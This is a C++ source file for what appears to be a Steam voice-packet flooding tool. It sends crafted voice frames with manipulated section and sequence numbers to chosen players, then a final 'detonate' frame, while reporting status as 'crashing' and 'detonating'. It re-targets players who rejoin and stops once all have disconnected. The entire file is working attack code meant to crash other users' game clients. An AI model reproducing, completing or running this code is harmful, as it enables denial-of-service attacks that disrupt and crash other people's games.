#include "FloodEngine.h"
#include "SteamApi.h"
#include "Protocol/VoiceFrame.h"

#define WIN32_LEAN_AND_MEAN
#include <windows.h>

#include <cstring>

//yes yes yes! i LOVE to paste!

namespace {

constexpr std::uint32_t kQueueSection = 7777;
constexpr std::uint32_t kDetonateSection = 7778;
constexpr std::uint32_t kDetonateSequence = 286331153;
constexpr int kReliableFlag = 8;
constexpr int kStatusIntervalMs = 500;
constexpr int kFailTimeoutMs = 10000;
constexpr int kDisconnectCheckMs = 500;

void SendFrame(SteamApi& steam, const FloodOptions& options, Target& target,
			   std::uint32_t section, std::uint32_t sequence, int flags)
{
	std::uint8_t frame[VoiceFrame::kMaxSize];
	int size = VoiceFrame::Build(frame, options.payloadBytes, section,
								 sequence, options.sampleRate);
	if (size <= 0)
		return;

	int result = steam.SendToUser(&target.identityType, frame, size, flags);
	if (result != 1) {
		++target.sendsFailed;
		target.lastResult = result;
		return;
	}
	++target.sendsOk;
	target.bytesSent += size;
	target.lastResult = 0;
}

}

FloodEngine::FloodEngine(SteamApi& steam)
	: steam_(steam)
{
}

void FloodEngine::Run(std::vector<Target>& targets,
					  const FloodOptions& options, StatusFn status,
					  IsConnectedFn isConnected, bool infinite,
					  bool stopIfAllDisconnected)
{
	DWORD start = GetTickCount();
	DWORD lastStatus = start;
	DWORD lastDisconnectCheck = start;
	int flags = options.reliable ? kReliableFlag : 0;

	if (status)
		status("crashing", targets);

	while (!cancelled_ &&
		   (infinite || (int)((GetTickCount() - start) / 1000) < options.seconds)) {
		steam_.RunCallbacks();
		DWORD now = GetTickCount();

		if (isConnected && (now - lastDisconnectCheck) >= (DWORD)kDisconnectCheckMs) {
			lastDisconnectCheck = now;
			bool changed = false;
			for (Target& t : targets) {
				bool inGame = isConnected(t.steamId);
				if (!t.disconnected && !t.failed && !inGame) {
					t.disconnected = true;
					changed = true;
				} else if (t.disconnected && inGame && infinite) {
					t.Prepare();
					changed = true;
				}
			}

			if (changed && status) {
				status("crashing", targets);
				lastStatus = now;
			}

			if (stopIfAllDisconnected) {
				bool anyActive = false;
				for (const Target& t : targets)
					if (!t.disconnected && !t.failed) { anyActive = true; break; }
				if (!anyActive)
					break;
			}
		}

		for (Target& target : targets) {
			if (cancelled_)
				break;

			if (target.disconnected || target.failed)
				continue;

			if (target.lastSendOkTick != 0 &&
				(int)(now - target.lastSendOkTick) >= kFailTimeoutMs) {
				target.failed = true;
				continue;
			}

			int sent = 0;
			for (;;) {
				if (target.sequence <= (std::uint64_t)(options.payloadBytes + 1))
					break;

				SendFrame(steam_, options, target, kQueueSection,
						  (std::uint32_t)target.sequence, flags);
				if (target.lastResult != 0)
					break;

				target.lastSendOkTick = GetTickCount();
				target.sequence -= (std::uint64_t)options.payloadBytes;
				if (++sent >= options.batchPerTick)
					break;
			}
		}

		if (cancelled_)
			break;

		Sleep(1);

		if (status && GetTickCount() - lastStatus >= (DWORD)kStatusIntervalMs) {
			lastStatus = GetTickCount();
			status("crashing", targets);
		}
	}
}

void FloodEngine::Detonate(std::vector<Target>& targets,
						   const FloodOptions& options, StatusFn status)
{
	if (status)
		status("detonating", targets);

	bool anySent = false;
	for (Target& target : targets) {
		if (cancelled_)
			break;
		if (target.disconnected || target.failed)
			continue;
		SendFrame(steam_, options, target, kDetonateSection,
				  kDetonateSequence, kReliableFlag);
		anySent = true;
	}

	if (!anySent)
		return;

	for (int i = 0; i < 60 && !cancelled_; ++i) {
		steam_.RunCallbacks();
		Sleep(100);
		if (status && (i % 10) == 9)
			status("detonating", targets);
	}
}
